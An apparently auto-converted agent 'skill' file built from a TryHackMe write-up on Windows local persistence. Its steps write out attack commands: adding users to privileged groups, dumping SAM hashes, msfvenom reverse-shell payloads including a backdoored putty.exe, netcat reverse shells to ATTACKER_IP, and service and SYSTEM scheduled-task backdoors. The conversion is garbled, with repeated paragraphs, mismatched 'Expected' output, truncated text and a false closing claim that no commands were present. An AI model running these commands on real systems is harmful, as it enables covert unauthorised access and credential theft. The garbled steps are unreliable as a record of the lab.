---
id: challenge-windows-local-persistence-5583c4
name: Windows Local Persistence
description: After gaining the first foothold on your target's internal network, you'll want to ensure you don't lose access to it before actually getting to the crown jewels. Establishing persistence is one of the first tasks we'll have as attackers when gaining access to a network. In simple terms, persistence refers to creating alternate ways to regain access to a host without going through the exploitation phase all over again. There are many reasons why you'd want to establish persistence as quick as possible, including: Re-exploitation isn't always possible: Some unstable exploits might kill the vuln
category: web
triggers: [windows local persistence, general, unknown, windows, local, persistence]
tools: [nmap, wget, netcat, python, file, evil-winrm]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-30a1f50bbe82
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# Windows Local Persistence

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-30a1f50bbe82.json` (`TECH-278BE6E810072CA2`)
**Source validation:** `imported`

## When to use

- Windows Local Persistence
- general
- Unknown

## Steps

### 1. Tampering With Unprivileged Accounts

Having an administrator's credential would be the easiest way to achieve persistence in a machine. However, to make it harder for the blue team to detect us, we can manipulate unprivileged users, which usually won't be monitored as much as administrators, and grant them administrative privileges somehow. Click the Start Machine button on this task before continuing. The machine will be available on your web browser, but if you prefer connecting via RDP, you can use the following credentials: Use Documented artifact: ommand Prompt C:\> net localgroup administrators thmuser0 /add

**Expected:** AttackBox user@AttackBox$ python3.9 /opt/impacket/examples/secretsdump.py -sam sam.bak -system system.bak LOCAL Impacket v0.9.24.dev1+20210704.162046.29ad5792 - Copyright 2021 SecureAuth Corporation [*] Target system bootKey: 0x41325422ca00e6552bb6508215d8b426 [*] Dumping local SAM hashes (uid:rid:lmhash:nthash) Administrator:500:aad3b435b51404eeaad3b435b51404ee:1cea1d7e8899f69e89088c4cb4bbdaa3::: Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0::: DefaultAccount:503:a

### 2. Tampering With Unprivileged Accounts (command 2)

Having an administrator's credential would be the easiest way to achieve persistence in a machine. However, to make it harder for the blue team to detect us, we can manipulate unprivileged users, which usually won't be monitored as much as administrators, and grant them administrative privileges somehow. Click the Start Machine button on this task before continuing. The machine will be available on your web browser, but if you prefer connecting via RDP, you can use the following credentials: Use Documented artifact: Command Prompt C:\> net localgroup "Backup Operators" thmuser1 /add

**Expected:** AttackBox user@AttackBox$ python3.9 /opt/impacket/examples/secretsdump.py -sam sam.bak -system system.bak LOCAL Impacket v0.9.24.dev1+20210704.162046.29ad5792 - Copyright 2021 SecureAuth Corporation [*] Target system bootKey: 0x41325422ca00e6552bb6508215d8b426 [*] Dumping local SAM hashes (uid:rid:lmhash:nthash) Administrator:500:aad3b435b51404eeaad3b435b51404ee:1cea1d7e8899f69e89088c4cb4bbdaa3::: Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0::: DefaultAccount:503:a

### 3. Tampering With Unprivileged Accounts (command 3)

Having an administrator's credential would be the easiest way to achieve persistence in a machine. However, to make it harder for the blue team to detect us, we can manipulate unprivileged users, which usually won't be monitored as much as administrators, and grant them administrative privileges somehow. Click the Start Machine button on this task before continuing. The machine will be available on your web browser, but if you prefer connecting via RDP, you can use the following credentials: Use Documented artifact: Command Prompt C:\> net localgroup "Remote Management Users" thmuser1 /add

**Expected:** AttackBox user@AttackBox$ python3.9 /opt/impacket/examples/secretsdump.py -sam sam.bak -system system.bak LOCAL Impacket v0.9.24.dev1+20210704.162046.29ad5792 - Copyright 2021 SecureAuth Corporation [*] Target system bootKey: 0x41325422ca00e6552bb6508215d8b426 [*] Dumping local SAM hashes (uid:rid:lmhash:nthash) Administrator:500:aad3b435b51404eeaad3b435b51404ee:1cea1d7e8899f69e89088c4cb4bbdaa3::: Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0::: DefaultAccount:503:a

### 4. Backdooring Files

Another method of establishing persistence consists of tampering with some files we know the user interacts with regularly. By performing some modifications to such files, we can plant backdoors that will get executed whenever the user accesses them. Since we don't want to create any alerts that could blow our cover, the files we alter must keep working for the user as expected. While there are many opportunities to plant backdoors, we will check the most commonly used ones. Executable Files If Documented artifact: msfvenom -a x64 --platform windows -x putty.exe -k -p windows/x64/shell_reverse_tcp lhost=ATTACKER_IP lport=4444 -b "\x00" -f exe -o puttyX.exe

**Expected:** Start-Process -NoNewWindow "c:\tools\nc64.exe" "-e cmd.exe ATTACKER_IP 4445" C:\Windows\System32\calc.exe ... AttackBox user@AttackBox$ nc -lvp 4445 ... Start-Process -NoNewWindow "c:\tools\nc64.exe" "-e cmd.exe ATTACKER_IP 4448" C:\Windows\system32\NOTEPAD.EXE $args[0]

### 5. Backdooring Files (command 2)

Another method of establishing persistence consists of tampering with some files we know the user interacts with regularly. By performing some modifications to such files, we can plant backdoors that will get executed whenever the user accesses them. Since we don't want to create any alerts that could blow our cover, the files we alter must keep working for the user as expected. While there are many opportunities to plant backdoors, we will check the most commonly used ones. Executable Files If Documented artifact: ──(kali㉿kali)-[~/payloads] └─$ ls index.raw launcher.bat liv0ff.ps1 live0fftheland.dll payload.hta thm.hta Start-Process -NoNewWindow "c:\tools\nc64.exe" "-e cmd.exe {target_ip} 4445" C:\Windows\System32\calc.exe ┌──(kali㉿kali)-[~/payloads] └─$ nc -lvp 4445 Ncat: Version 7.92 ( https://nmap.org/ncat ) Ncat: Listening on :::4445 Ncat: Listening on 0.0.0.0:4445 Ncat: Connection from {target_ip}. Ncat: Connection from {target_ip}:49732. Microsoft Windows [Version 10.0.17763.182

**Expected:** Start-Process -NoNewWindow "c:\tools\nc64.exe" "-e cmd.exe ATTACKER_IP 4445" C:\Windows\System32\calc.exe ... AttackBox user@AttackBox$ nc -lvp 4445 ... Start-Process -NoNewWindow "c:\tools\nc64.exe" "-e cmd.exe ATTACKER_IP 4448" C:\Windows\system32\NOTEPAD.EXE $args[0]

### 6. Backdooring Files (command 3)

Another method of establishing persistence consists of tampering with some files we know the user interacts with regularly. By performing some modifications to such files, we can plant backdoors that will get executed whenever the user accesses them. Since we don't want to create any alerts that could blow our cover, the files we alter must keep working for the user as expected. While there are many opportunities to plant backdoors, we will check the most commonly used ones. Executable Files If Documented artifact: PS C:\Users\Administrator> Start-Process -NoNewWindow "c:\tools\nc64.exe" "-e cmd.exe {target_ip} 4448" PS C:\Users\Administrator> C:\Windows\system32\NOTEPAD.EXE $args[0] ┌──(kali㉿kali)-[~/payloads] └─$ nc -lvp 4448 Ncat: Version 7.92 ( https://nmap.org/ncat ) Ncat: Listening on :::4448 Ncat: Listening on 0.0.0.0:4448 Ncat: Connection from {target_ip}. Ncat: Connection from {target_ip}:49804. Microsoft Windows [Version 10.0.17763.1821] (c) 2018 Microsoft Corporation. All ri

**Expected:** Start-Process -NoNewWindow "c:\tools\nc64.exe" "-e cmd.exe ATTACKER_IP 4445" C:\Windows\System32\calc.exe ... AttackBox user@AttackBox$ nc -lvp 4445 ... Start-Process -NoNewWindow "c:\tools\nc64.exe" "-e cmd.exe ATTACKER_IP 4448" C:\Windows\system32\NOTEPAD.EXE $args[0]

### 7. Abusing Services

Windows services offer a great way to establish persistence since they can be configured to run in the background whenever the victim machine is started. If we can leverage any service to run something for us, we can regain control of the victim machine each time it is started. A service is basically an executable that runs in the background. When configuring a service, you define which executable will be used and select if the service will automatically run when the machine starts or should be Documented artifact: sc.exe create THMservice binPath= "net user Administrator Passwd123" start= auto sc.exe start THMservice

**Expected:** Command Prompt C:\> sc.exe qc THMService3 [SC] QueryServiceConfig SUCCESS SERVICE_NAME: THMService3 TYPE : 10 WIN32_OWN_PROCESS START_TYPE : 2 AUTO_START ERROR_CONTROL : 1 NORMAL BINARY_PATH_NAME : C:\MyService\THMService.exe LOAD_ORDER_GROUP : TAG : 0 DISPLAY_NAME : THMService3 DEPENDENCIES : SERVICE_START_NAME : NT AUTHORITY\Local Service ... Command Prompt C:\> sc.exe qc THMservice3 [SC] QueryServiceConfig SUCCESS SERVICE_NAME: THMservice3 TYPE : 10 WIN32_OWN_PROCESS START_TYPE : 2 AUTO_START

### 8. Abusing Services (command 2)

Windows services offer a great way to establish persistence since they can be configured to run in the background whenever the victim machine is started. If we can leverage any service to run something for us, we can regain control of the victim machine each time it is started. A service is basically an executable that runs in the background. When configuring a service, you define which executable will be used and select if the service will automatically run when the machine starts or should be Documented artifact: AttackBox user@AttackBox$ msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4448 -f exe-service -o rev-svc.exe

**Expected:** Command Prompt C:\> sc.exe qc THMService3 [SC] QueryServiceConfig SUCCESS SERVICE_NAME: THMService3 TYPE : 10 WIN32_OWN_PROCESS START_TYPE : 2 AUTO_START ERROR_CONTROL : 1 NORMAL BINARY_PATH_NAME : C:\MyService\THMService.exe LOAD_ORDER_GROUP : TAG : 0 DISPLAY_NAME : THMService3 DEPENDENCIES : SERVICE_START_NAME : NT AUTHORITY\Local Service ... Command Prompt C:\> sc.exe qc THMservice3 [SC] QueryServiceConfig SUCCESS SERVICE_NAME: THMservice3 TYPE : 10 WIN32_OWN_PROCESS START_TYPE : 2 AUTO_START

### 9. Abusing Services (command 3)

Windows services offer a great way to establish persistence since they can be configured to run in the background whenever the victim machine is started. If we can leverage any service to run something for us, we can regain control of the victim machine each time it is started. A service is basically an executable that runs in the background. When configuring a service, you define which executable will be used and select if the service will automatically run when the machine starts or should be Documented artifact: sc.exe create THMservice2 binPath= "C:\windows\rev-svc.exe" start= auto sc.exe start THMservice2

**Expected:** Command Prompt C:\> sc.exe qc THMService3 [SC] QueryServiceConfig SUCCESS SERVICE_NAME: THMService3 TYPE : 10 WIN32_OWN_PROCESS START_TYPE : 2 AUTO_START ERROR_CONTROL : 1 NORMAL BINARY_PATH_NAME : C:\MyService\THMService.exe LOAD_ORDER_GROUP : TAG : 0 DISPLAY_NAME : THMService3 DEPENDENCIES : SERVICE_START_NAME : NT AUTHORITY\Local Service ... Command Prompt C:\> sc.exe qc THMservice3 [SC] QueryServiceConfig SUCCESS SERVICE_NAME: THMservice3 TYPE : 10 WIN32_OWN_PROCESS START_TYPE : 2 AUTO_START

### 10. Abusing Scheduled Tasks

We can also use scheduled tasks to establish persistence if needed. There are several ways to schedule the execution of a payload in Windows systems. Let's look at some of them: Task Scheduler The most common way to schedule tasks is using the built-in Windows task scheduler. The task scheduler allows for granular control of when your task will start, allowing you to configure tasks that will activate at specific hours, repeat periodically or even trigger when specific system events occur. From Documented artifact: Command Prompt C:\> schtasks /create /sc minute /mo 1 /tn THM-TaskBackdoor /tr "c:\tools\nc64 -e cmd.exe ATTACKER_IP 4449" /ru SYSTEM SUCCESS: The scheduled task "THM-TaskBackdoor" has successfully been created.

**Expected:** AttackBox user@AttackBox$ nc -lvp 4449

### 11. Abusing Scheduled Tasks (command 2)

We can also use scheduled tasks to establish persistence if needed. There are several ways to schedule the execution of a payload in Windows systems. Let's look at some of them: Task Scheduler The most common way to schedule tasks is using the built-in Windows task scheduler. The task scheduler allows for granular control of when your task will start, allowing you to configure tasks that will activate at specific hours, repeat periodically or even trigger when specific system events occur. From Documented artifact: Command Prompt C:\> schtasks /query /tn thm-taskbackdoor Folder: \ TaskName Next Run Time Status ======================================== ====================== =============== thm-taskbackdoor 5/25/2022 8:08:00 AM Ready

**Expected:** AttackBox user@AttackBox$ nc -lvp 4449

### 12. Abusing Scheduled Tasks (command 3)

We can also use scheduled tasks to establish persistence if needed. There are several ways to schedule the execution of a payload in Windows systems. Let's look at some of them: Task Scheduler The most common way to schedule tasks is using the built-in Windows task scheduler. The task scheduler allows for granular control of when your task will start, allowing you to configure tasks that will activate at specific hours, repeat periodically or even trigger when specific system events occur. From Documented artifact: Command Prompt C:\> c:\tools\pstools\PsExec64.exe -s -i regedit

**Expected:** AttackBox user@AttackBox$ nc -lvp 4449

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
